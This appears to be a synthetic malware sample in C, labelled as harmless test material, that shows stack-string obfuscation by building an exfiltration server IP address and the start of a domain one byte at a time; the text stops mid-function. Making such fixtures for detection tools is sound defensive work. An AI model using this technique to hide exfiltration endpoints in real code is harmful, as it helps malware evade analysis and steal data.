/*
 * sample_08_stack.c  –  SYNTHETIC MALWARE SAMPLE (safe, no real threat)
 * Obfuscation level : STACK STRINGS (all IoCs)
 * Simulates        : Fully stack-string obfuscated exfil agent
 */
#include <stdio.h>

void exfil_agent(void) {
    /* Exfil server IP */
    char exfil_ip[14];
    exfil_ip[0] = 0x31; /* '1' */
    exfil_ip[1] = 0x39; /* '9' */
    exfil_ip[2] = 0x38; /* '8' */
    exfil_ip[3] = 0x2e; /* '.' */
    exfil_ip[4] = 0x35; /* '5' */
    exfil_ip[5] = 0x31; /* '1' */
    exfil_ip[6] = 0x2e; /* '.' */
    exfil_ip[7] = 0x31; /* '1' */
    exfil_ip[8] = 0x30; /* '0' */
    exfil_ip[9] = 0x30; /* '0' */
    exfil_ip[10] = 0x2e; /* '.' */
    exfil_ip[11] = 0x37; /* '7' */
    exfil_ip[12] = 0x37; /* '7' */
    exfil_ip[13] = '\0';

    /* Exfil server domain */
    char exfil_dom[21];
    exfil_dom[0] = 0x65; /* 'e' */
